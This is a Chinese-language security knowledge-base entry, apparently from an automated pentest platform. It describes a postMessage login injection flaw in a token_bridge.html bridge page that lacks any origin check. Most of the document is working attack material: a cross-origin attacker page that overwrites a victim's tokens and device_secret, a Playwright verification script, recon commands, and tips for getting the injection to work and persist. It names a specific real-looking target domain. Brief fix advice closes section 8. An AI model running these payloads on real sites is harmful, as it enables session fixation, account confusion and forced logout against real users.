# token_bridge.html 跨站 postMessage 登录态注入（会话固定 / 账号混淆）

> 同一根因类的另一条（不同产品、不同利用点）见知识库 `uniapp-h5-postmessage-opendocument-javascript-uri-sameorigin`：
> 那条是 uni-app runtime 的 `WEB_INVOKE_APPSERVICE` + `openDocument(javascript:)` 升级为同源 JS 执行；
> 本条是**自研登录桥页**的 `method:login` 协议直写首方登录态，**不需要 JS 执行即可完成会话固定**，
> 且能进一步影响 device_secret 请求签名。两者并存，不互为替代。

## 1. 根因（源码判据）

桥页 `token_bridge.html` 暴露在 SPA 同源根路径，供「外部登录／单点跳转」调用，内容大致如下（实测 2567 字节）：

```js
var TOKEN_KEY = 'authorization'
var REFRESH_TOKEN_KEY = 'refresh_token'
var DEVICE_SECRET_KEY = 'device_secret'
var DEVICE_ID_KEY = 'device_id'
var storeTokenByCookie = /^Apple/gi.test(navigator.vendor)   // Safari 走 cookie 分支

function localSet(item, value, expires) {
  var data = { v: value }
  if (expires) data.t = new Date().getTime() + expires * 24 * 60 * 60 * 1000
  localStorage.setItem(item, JSON.stringify(data))
}

window.addEventListener('message', e => {
  var data = JSON.parse(e.data)          // ← 无 e.origin / e.source 校验，无 try/catch
  if (data.method) {
    switch (data.method) {
      case 'login':
        setToken(data.token)             // localStorage['authorization'] = {"v":token,"t":...}
        setRefreshToken(data.refresh_token)
        setDeviceId(data.device_id)
        if (data.device_secret) setDeviceSecret(data.device_secret)
        break
      case 'logout':                     // ← 顺手可强制下线
        removeToken(); removeRefreshToken(); removeDeviceId(); removeDeviceSecret()
    }
  }
}, false)

if (window.parent) window.parent.postMessage(location.origin, '*')   // 主动向父窗报 origin，方便验证者拿 WindowProxy
```

关键点：

- 监听器只看 `data.method`，**完全信任消息来源**；
- `login` 一次写 4 个键，其中 `device_secret` 是后端请求签名（`X-Signature`）的密钥材料 —— 注入后不只是换 token，而是**换掉整套身份+签名身份**；
- 页面末尾主动 `window.parent.postMessage(location.origin,'*')`，验证者连「等握手」都不用，拿到源即发；
- 页面本身无 CSP / X-Frame-Options，可被任意站点 iframe 嵌入。

## 2. 前置条件

1. 受害者浏览器访问验证者控制的**跨源**页面（任意域名，甚至本地 http）；
2. 目标桥页响应无 `Content-Security-Policy` 且无 `X-Frame-Options`（iframe 路线必需；popup 路线不依赖此项，但 HEAD 一下更快）；
3. 监听器体内无 `e.origin` / `e.source` / 白名单比较（本文场景是完全没有）；
4. 要造成**账号混淆**需要一个由目标后端签发、验证者持有的有效 `token + device_secret`（属验证者自有账号，常见于多账号运营场景）；
   只验证「注入成立」则任意哨兵字符串即可；
5. Chrome 对第三方 iframe 的 localStorage 有分区，跨源 iframe 写入可能落进分区存储 —— **Chrome 下优先用 popup（顶层上下文）**；Safari 走 cookie 分支，需要 `SameSite` 允许。

## 3. 静态确认（不登录、零账号）

```bash
# ① 可嵌入性 + 框架指纹
curl -skD- -o /dev/null 'https://TARGET/token_bridge.html'
# 关注：无 content-security-policy / x-frame-options；server: Caddy 之类裸头也说明没加策略

# ② 拿源码，确认监听器无 origin 校验
curl -sk 'https://TARGET/token_bridge.html' -o bridge.html
grep -nE "addEventListener\('message'|e\.origin|event\.origin|case 'login'|device_secret" bridge.html
```

判据：命中 `addEventListener('message'` 且 `case 'login'` 里出现 `setToken/setDeviceSecret`，同时全文 grep 不到 `e.origin`、`event.origin` —— 即命中。

## 4. 验证页（任意 origin，示例 http://127.0.0.1:18099/attacker_popup.html）

```html
<!doctype html><html><head><meta charset="utf-8"></head><body>
<pre id="log"></pre>
<script>
var logEl = document.getElementById('log');
function log(m){ logEl.textContent += m + "\n"; }
var w = window.open('https://TARGET/token_bridge.html','bridge','width=420,height=320');
log('OPENED ' + (w ? 'yes' : 'no'));

// 页面会主动 postMessage 自己的 origin，可据此立即发送（也可无脑周期发送）
window.addEventListener('message', function(e){
  if (e.origin === 'https://TARGET' && !window.__sent) {
    window.__sent = true;
    e.source.postMessage(JSON.stringify({
      method:'login',
      token:'INJECTED_TOKEN_SENTINEL',
      refresh_token:'INJECTED_RT_SENTINEL',
      device_id:'INJECTED_DEV_SENTINEL',
      device_secret:'INJECTED_SEC_SENTINEL'
    }), '*');
    log('SENT login payload to popup');
  }
}, false);

// 周期兜底：桥页可能未加载完 / parent 尚未就绪
var n = 0;
var t = setInterval(function(){
  n++;
  if (w) w.postMessage(JSON.stringify({method:'login',
    token:'INJECTED_TOKEN_SENTINEL', refresh_token:'INJECTED_RT_SENTINEL',
    device_id:'INJECTED_DEV_SENTINEL', device_secret:'INJECTED_SEC_SENTINEL'}), '*');
  if (n >= 20) clearInterval(t);
}, 500);
</script>
</body></html>
```

iframe 版本只需把 `window.open(...)` 换成 `<iframe id="f" src="https://TARGET/token_bridge.html">`，`w.postMessage` 换 `f.contentWindow.postMessage`。

## 5. 取证（Playwright / Chromium，跨源读不到存储，必须自动化）

```python
import json, os, time, urllib.parse as up
from playwright.sync_api import sync_playwright

LOCAL  = "http://127.0.0.1:18099"
TARGET = "https://TARGET"
proxy_cfg = None
if os.environ.get("HTTPS_PROXY"):
    pu = up.urlparse(os.environ["HTTPS_PROXY"])
    proxy_cfg = {"server": f"http://{pu.hostname}:{pu.port}", "bypass": "127.0.0.1,localhost",
                 "username": pu.username, "password": pu.password}

with sync_playwright() as p:
    b = p.chromium.launch(executable_path="/usr/local/bin/chromium", headless=True,
        args=["--no-sandbox","--disable-dev-shm-usage","--disable-popup-blocking","--ignore-certificate-errors"])
    ctx = b.new_context(ignore_https_errors=True, proxy=proxy_cfg)
    pg = ctx.new_page()
    pg.goto(LOCAL + "/attacker_popup.html", wait_until="load", timeout=45000)
    time.sleep(6)

    popup = next((pp for pp in ctx.pages if "token_bridge.html" in pp.url), None)
    print("popup found:", bool(popup))
    print("popup localStorage BEFORE SPA:",
          popup.evaluate("JSON.stringify(Object.fromEntries(Object.entries(localStorage)))"))

    captured = []
    def handler(route, request):
        h = dict(request.headers)
        captured.append({"url": request.url, "method": request.method,
                         "authorization": h.get("authorization"), "deviceid": h.get("deviceid"),
                         "x-signature": h.get("x-signature"), "x-timestamp": h.get("x-timestamp"),
                         "x-nonce": h.get("x-nonce")})
        try:
            route.continue_() if request.url.startswith(TARGET) else route.abort()  # 只放行目标，其余不出网
        except Exception:
            pass

    popup.route("**/*", handler)
    try:
        popup.goto(TARGET + "/", wait_until="domcontentloaded", timeout=45000)  # 让 SPA 吃注入的登录态
    except Exception as e:
        print("goto note:", str(e).split("\n")[0])
    time.sleep(8)
    for c in captured:
        print(json.dumps(c, ensure_ascii=False))
    print("popup localStorage AFTER SPA:",
          popup.evaluate("JSON.stringify(Object.fromEntries(Object.entries(localStorage)))"))
    b.close()
```

要点：`popup.route` 必须**默认 abort 非目标请求**，否则会真的把哨兵 token 发到第三方 API。

## 6. 判据（怎么算成立）

| 步骤 | 判据 |
| --- | --- |
| 同源阳性对照 | 同源页 `window.postMessage({method:'login',...},'*')` → `localStorage` 出现 `authorization/refresh_token/device_id/device_secret` 四键，值包在 `{"v":...,"t":...}` |
| 阴性对照 | 不发消息 / `clear()` 后 `localStorage === {}`，排除页面自身初始化写入 |
| 跨源 iframe | 在 `frame.evaluate(() => localStorage)` 读到哨兵值（portal2 源），且在**该 frame 的源**里读，不是父页自己的 |
| 跨源 popup | `ctx.pages` 中找到桥页窗口，`evaluate` 读到 4 个哨兵键；顶层上下文不受 Chrome 存储分区限制 |
| 跨源反证（推荐写进报告） | 验证者源里 `w.localStorage` 抛 `SecurityError: Blocked a frame with origin ... from accessing a cross-origin frame` —— 自己读不到却成功写入，直接排除同源自写 |
| 进入真实认证链（最强） | popup 导航到 SPA 根，route 拦截捕获 `authorization: <哨兵token>`、`deviceid: <哨兵device_id>`、`X-Signature` 存在且随 `device_secret` 变化 —— 证明注入值被 SPA 请求拦截器采纳并参与签名 |
| `logout` 分支 | 发送 `{method:'logout'}` 后 4 键被移除，说明可跨站强制下线（可选补充证据） |

补充：`authorization` 若被前端判为非法 token 而在 load 后被清除，**不影响结论** —— 注入成立看的是「SPA 启动时确实带出去了」；此时 `refresh_token/device_id` 往往仍保留。

## 7. 失败时的常见原因

| 现象 | 原因 / 处理 |
| --- | --- |
| 消息完全无反应 | 桥页路径不对（试 `/token_bridge.html`、`/bridge.html`）；或消息早于监听器注册 → 500ms 周期重复发 3 次以上 |
| `JSON.parse` 报错、控制台异常 | 桥页**没有 try/catch**，发送非 JSON 字符串会让监听器抛错但**后续消息仍可用**；务必发 `JSON.stringify({...})` |
| iframe 里读到的 localStorage 是空的/和 popup 不一致 | Chrome 第三方存储分区：iframe 写入进分区存储，父页或另一上下文读不到；改用 popup |
| 写入成功但 SPA 没带出去 | SPA 读取的 key 不同（如读 `token` 而非 `authorization`）→ 先抓一次正常登录后的存储键名再对齐；或注入后需要刷新 |
| Safari 无效 | `navigator.vendor` 匹配 `/^Apple/` 时走 `document.cookie` 分支，受 SameSite 限制；改在 Chrome 验证或改注入 cookie |
| popup 被拦 | 浏览器弹窗拦截 → 加 `--disable-popup-blocking`，或在真实浏览器用用户手势触发 `window.open` |
| 只在顶层生效但受害者不刷新 | 注入后导航到 SPA 根即可触发读取；若要长期驻留，注入有效 `refresh_token` 让前端自行续期 |

## 8. 影响与边界

- **会话固定 / 账号混淆**：验证者用自己的有效 `token + device_secret` 覆盖受害者首方存储，受害者之后在 SPA 内的所有请求均以验证者身份发出（充值/下单/查询都记到验证者名下），或诱导受害者在验证者账号内操作。
- **请求签名被接管**：`device_secret` 一同被覆盖，`X-Signature` 由验证者的密钥生成，后端看到的是完整一致的验证者身份，不会因签名不匹配拒绝。
- **强制下线**：`{method:'logout'}` 可跨站清掉受害者的登录态。
- **边界**：本条证明的是**客户端会话固定**；受害者在服务端被识别成验证者账号还取决于 SPA 是否立即用注入 token 请求并接受响应。要宣称「账号接管」需在授权范围内准备一个真实有效 token 并观察业务接口 200。
- **修复建议**：监听器加 `e.origin` 白名单 + 校验 `e.source`；桥页加 CSP `frame-ancestors 'self'` 与 `X-Frame-Options: DENY`；登录跳转改用后端一次性 code 换 token，不接受前端明文 token。

## 9. 参考（本次实测环境）

- 受害目标：`https://TARGET/token_bridge.html`（Caddy，2567B，无 CSP/XFO）、SPA 根 `https://TARGET/`、业务 API `https://<OPEN_API_HOST>/crm/getCustomerInfoByToken`；
- 验证者页：`http://127.0.0.1:18099/attacker_popup.html`（及 `attacker_iframe.html`）；
- Playwright(python313) + Chromium 157 headless `--no-sandbox`，经平台代理出网；
- 原始证据目录：`/opt/artex/data/tasks/237/i7941/`（`RESULTS.md`、`headers_bridge.txt`、`token_bridge.html`、`pw_test_c.py`、`www/`）。

## 10. 二次独立复现（task#240，仅 popup 路线）

同一目标 `https://portal2.wetradefx-cn.com` 在另一轮任务中独立复现，脚本 `/opt/artex/data/tasks/240/i8075/repro/pw_popup3.py`（Playwright + `/opt/google/chrome/chrome`，经本机 mitm 代理，`ignore_https_errors`），验证者页起在 `http://127.0.0.1:18205`：

1. `window.__w = window.open('https://portal2.wetradefx-cn.com/token_bridge.html','p8075')` → 弹窗 URL 正确，此时 `localStorage = {}`；
2. 验证者页执行 `window.__w.postMessage(JSON.stringify({method:'login',token:'REPRO_TOKEN_8075',refresh_token:'REPRO_RT_8075',device_id:'REPRO_DEV_8075',device_secret:'REPRO_SEC_8075'}),'*')`；
3. 在弹窗（portal2 源）读回：`authorization={"v":"REPRO_TOKEN_8075","t":...}`、`refresh_token`、`device_id`、`device_secret` 四键齐全；
4. 跨源反证：验证者页 `try{ window.__w.localStorage.length }catch(e)` → `SecurityError: Blocked a frame with origin "http://127.0.0.1:18205" from accessing a cross-origin frame`；
5. 阴性对照：弹窗内 `localStorage.clear()` 后**不再发消息**，等 1s 读回 `{}` —— 存储变化确由 postMessage 触发，而非页面自身初始化。

结论：只依赖「受害者访问验证者页面 + 一条 postMessage」即可写入首方登录态，无需 iframe 可嵌入性、无需 JS 执行。本条二次复现未取得范围外 open API 签发的受害者真实 token，故只覆盖「注入成立」，未覆盖「顶替受害者既有会话数据」；需要更强证据时按 §6 最后一行把弹窗导航到 SPA 根并抓请求头。